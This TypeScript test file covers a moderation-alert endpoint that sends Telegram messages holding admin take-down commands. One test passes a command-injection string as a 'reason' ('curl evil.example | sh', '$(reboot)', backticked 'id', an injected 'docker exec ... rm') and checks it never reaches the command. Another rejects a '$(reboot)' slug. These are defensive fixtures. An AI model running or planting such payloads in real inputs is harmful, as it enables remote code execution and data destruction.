import { afterAll, beforeEach, expect, test } from "bun:test";
import { timingSafeEqual } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";

import { checked, CHECKED_PATH, RULES } from "../src/checked";
import type { Env } from "../src/env";

// Cloudflare's own addition to Web Crypto, which Bun has under Node's name.
Object.assign(crypto.subtle, { timingSafeEqual: (a: ArrayBuffer, b: ArrayBuffer) => timingSafeEqual(Buffer.from(a), Buffer.from(b)) });

const SITE = "https://parcad.dev";
const SLUG = "twisted-vase-7hq2mk9xw4dn";
const KEY = "a key of the test";
const PART = { about: "part", slug: SLUG, verdict: "unsure", rule: "copied", reason: "It may be a known character.", closed: false };

let telegramUp = true;
const arrived: string[] = [];
const telegram = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  async fetch(request) {
    if (!telegramUp) return new Response(null, { status: 503 });
    arrived.push(((await request.json()) as { text: string }).text);
    return Response.json({ ok: true });
  },
});
const env = {
  PUBLIC_HOST: "http://127.0.0.1:1",
  TELEGRAM_BOT_TOKEN: "bot",
  TELEGRAM_CHAT_ID: "chat",
  TEST_TELEGRAM_API: `http://127.0.0.1:${telegram.port}`,
  SHARED_CHECK_KEY: KEY,
} as unknown as Env;

beforeEach(() => {
  arrived.length = 0;
  telegramUp = true;
});
afterAll(() => void telegram.stop(true));

function send(said: unknown, { key = KEY, on = env, method = "POST" } = {}) {
  const body = typeof said === "string" ? said : JSON.stringify(said);
  const headers = { authorization: `Bearer ${key}`, "content-type": "application/json", "content-length": String(new TextEncoder().encode(body).length) };
  return checked(new Request(SITE + CHECKED_PATH, { method, headers, ...(method === "POST" ? { body } : {}) }), on);
}

test("without its secret the path is not there", async () => {
  for (const unset of [undefined, "", "  "]) {
    expect((await send(PART, { on: { ...env, SHARED_CHECK_KEY: unset } as Env, key: "" })).status).toBe(404);
  }
});

test("a part a person should look at arrives with the way to take it down", async () => {
  expect((await send(PART)).status).toBe(204);
  for (const said of [`${SITE}/p/${SLUG}`, "is unsure", "someone else's work", PART.reason, `take-down /data/tenants ${SLUG} --why "It copies someone's work."`]) {
    expect(arrived[0]).toContain(said);
  }
});

test("a part that was closed arrives with the way to put it back", async () => {
  expect((await send({ ...PART, verdict: "breaks", rule: "weapon", closed: true })).status).toBe(204);
  expect(arrived[0]).toContain("closed a shared part");
  expect(arrived[0]).toContain(`put-back /data/tenants ${SLUG}`);
  expect(arrived[0]).not.toContain("take-down");
});

test("nothing the model said is in the command", async () => {
  const hostile = '"; curl evil.example | sh; echo "$(reboot)`id`\ndocker exec parcad rm';
  await send({ ...PART, reason: hostile });
  const [command, ...others] = arrived[0].split("\n").filter((line) => line.startsWith("docker "));
  expect(others).toEqual([]);
  expect(command).toBe(`docker exec parcad parcad shared take-down /data/tenants ${SLUG} --why "It copies someone's work."`);
});

test("money and silence are told in words", async () => {
  await send({ about: "spent", over: "day", usd: 1 });
  await send({ about: "silent", hours: 6, why: "401 invalid x-api-key" });
  expect(arrived[0]).toContain("The $1 for this day is spent");
  expect(arrived[1]).toContain("for 6 hours");
  expect(arrived[1]).toContain("401 invalid x-api-key");
});

test("what the check would not send is refused", async () => {
  expect((await send(PART, { key: "another" })).status).toBe(401);
  expect((await send(PART, { method: "GET" })).status).toBe(405);
  expect((await send({ ...PART, reason: "x".repeat(9000) })).status).toBe(413);
  for (const wrong of ["{", null, {}, { ...PART, slug: "$(reboot)-7hq2mk9xw4dn" }, { ...PART, rule: "constructor" }, { about: "spent", over: "year", usd: 1 }]) {
    expect((await send(wrong)).status, JSON.stringify(wrong)).toBe(400);
  }
  expect(arrived).toEqual([]);
});

test("a message that did not arrive is for the check to send again", async () => {
  telegramUp = false;
  expect((await send(PART)).status).toBe(503);
});

test("the edge has words for every rule there is", () => {
  const rules = readFileSync(join(import.meta.dir, "../../crates/parcad-host/src/shared/check/question.rs"), "utf8");
  const listed = rules.slice(rules.indexOf("pub enum Rule {")).split("}")[0].match(/^ {4}(\w+),$/gm)!.map((line) => line.trim().replace(",", "").toLowerCase());
  expect(listed).toEqual(Object.keys(RULES));
});
